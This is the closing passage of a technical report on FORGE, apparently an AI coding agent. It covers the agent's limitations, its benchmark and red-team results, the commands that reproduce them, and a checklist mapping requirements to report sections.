| preparing the demo | the six agents loaded only from this repo's `.forge/agents`, so an unseen repo had none | shipped as built-in defaults; a test loads them in an empty repo |

\newpage

## 9. Limitations and future work

- **Windows sandboxing.** On native Windows, shell commands run on the host (with the policy
  engine) unless Docker Desktop is used with `--sandbox container`. PowerShell commands are
  classified with a conservative allowlist rather than a full AST.
- **Type checking.** `mypy src` still reports 39 errors in 19 files (mostly missing annotations on
  third-party objects). CI does not gate on mypy; this is the next clean-up.
- **Mutation testing.** 323 mutants survive (most in the policy engine and its rules), and 313
  crashed the test process, so their result is unknown. Mutation testing runs on Linux only.
- **Benchmark size.** SWE-bench was run once on 50 tasks with a low cost cap; the NDV rehearsal
  repositories are small. A larger cap and repeated runs would give a tighter estimate.
- **Prices.** Costs come from a static list-price table and must be
  updated when providers change prices.

## 10. Conclusion

FORGE meets every MUST and SHOULD requirement of NDV-SRS-2026-007 and exceeds the measured
targets: 62% of the SWE-bench Verified sample resolved against a 35% target, at $0.043 per task
against a $0.60 limit; 9/9 NDV-style rehearsal tasks passed unattended; 0 breaches in 45
red-team attacks; 84.7% prompt-cache hits; 93% coverage and a 92.4% mutation score; green CI on
Linux, macOS and Windows. Most of this rests on one design choice: every side effect passes
through a single chokepoint, so one permission engine, one set of hooks and one checkpoint store
protect the main agent, every subagent and every MCP tool.

## Appendix A: Reproducing the results

```
uv sync
uv run pytest -q                                   # 788 tests, offline
uv run python scripts/redteam_report.py            # docs/redteam-report.md
uv run python scripts/bench_perf.py                # docs/perf-results.md
uv run python scripts/quality_report.py            # docs/quality-results.md (after mutmut)
uv run python scripts/record_cassettes.py --report # docs/cache-results.md
# needs OPENAI_API_KEY (in .env):
uv run python scripts/ndv_readiness.py             # docs/ndv-readiness.md
uv run python scripts/swebench_run.py --max-cost 0.06 --output-dir benchmarks/swebench/final
uv run python scripts/swebench_run.py --report <grader report> --output-dir benchmarks/swebench/final
```

## Appendix B: Requirement checklist (brief §12)

| Item | Where |
|---|---|
| FR-01 loop, parallel tools, limits, Esc | §3.1 |
| FR-02 toolset, JSON Schema, structured errors | §3.2 |
| FR-03 stale-write protection | §3.3 |
| FR-04 4 modes, scoped rules, shell AST | §5.1, §5.2 |
| FR-05 plan mode, live to-do list | §3.4 |
| FR-06 6 subagents, isolated contexts | §4.1 |
| FR-07 worktrees, automatic merge | §4.2 |
| FR-08 exact tokens, compaction, ≥ 60% cache | §6.1 |
| FR-09 FORGE.md, `/remember`, < 300 ms index | §6.2 |
| FR-10 checkpoints, `/rewind`, kill -9 → `--resume` | §6.3 |
| FR-11 6 hook events, exit 2 blocks | §5.3 |
| FR-12 MCP client (stdio + HTTP) and server (`--mcp-server`) | §3.2 |
| FR-13 self-verification with evidence | §3.5 |
| FR-14 headless stream-json, exit codes, Action, no force-push | §3.6 |
| FR-15 2 providers, failover, `/cost`, hard cap | §3.7 |
| FR-16 slash commands, lazy skills | §3.2 (`Skill`), `docs/architecture.md` |
| FR-17 OpenTelemetry, JSONL transcript, dashboard | `docs/architecture.md` §6 |
| Security NFRs, 0 red-team breaches | §5.4, §5.5 |
| Coverage, mutation, offline cassettes | §8 |
| Linux, macOS, Windows | §8.2 |
| ADRs justify every CrewAI bypass | §2.3, ADR-002 |
| No forbidden agents or SDKs | §2.3 |
